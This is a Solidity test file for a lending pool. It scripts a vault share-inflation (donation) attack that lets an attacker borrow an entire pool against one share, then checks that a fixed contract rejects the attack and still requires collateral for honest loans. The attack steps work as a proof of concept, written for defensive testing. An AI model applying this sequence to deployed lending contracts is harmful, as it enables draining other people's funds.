// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Token, Vault, Lending, LendingFixed} from "../src/Lending.sol";

contract AttackTest {
    uint256 constant POOL = 1_000_000e18;
    uint256 constant ATTACKER = 2_000e18;

    Token token = new Token();
    Vault vault = new Vault(token);

    function attack(Lending pool) internal {
        token.mint(address(pool), POOL);
        token.mint(address(this), ATTACKER);

        // Own the vault's only share: one unit, worth almost nothing.
        token.transfer(address(vault), 1);
        vault.deposit(1);

        // Donate to the vault, so the price of that share explodes.
        token.transfer(address(vault), ATTACKER - 1);

        // The rate rounds down to zero, so any loan looks safe.
        vault.transferShares(address(pool), 1);
        pool.borrow(1, POOL);
    }

    function test_attackerEmptiesThePool() public {
        Lending pool = new Lending(token, vault);
        attack(pool);
        require(token.balanceOf(address(pool)) == 0, "pool still has money");
        require(token.balanceOf(address(this)) == POOL, "attacker did not profit");
    }

    function test_fixStopsTheAttack() public {
        LendingFixed pool = new LendingFixed(token, vault);
        try this.attackExternal(pool) {
            revert("attack worked");
        } catch Error(string memory reason) {
            require(keccak256(bytes(reason)) == keccak256("bad price"), reason);
        }
    }

    function test_honestLoanStillNeedsCollateral() public {
        LendingFixed pool = new LendingFixed(token, vault);
        token.mint(address(pool), POOL);
        token.mint(address(this), ATTACKER);
        token.transfer(address(vault), 1_000e18);
        vault.deposit(1_000e18);
        vault.transferShares(address(pool), 100e18);
        try pool.borrow(100e18, 101e18) {
            revert("under-collateralised loan allowed");
        } catch {}
        pool.borrow(100e18, 100e18);
    }

    function attackExternal(Lending pool) external {
        attack(pool);
    }
}
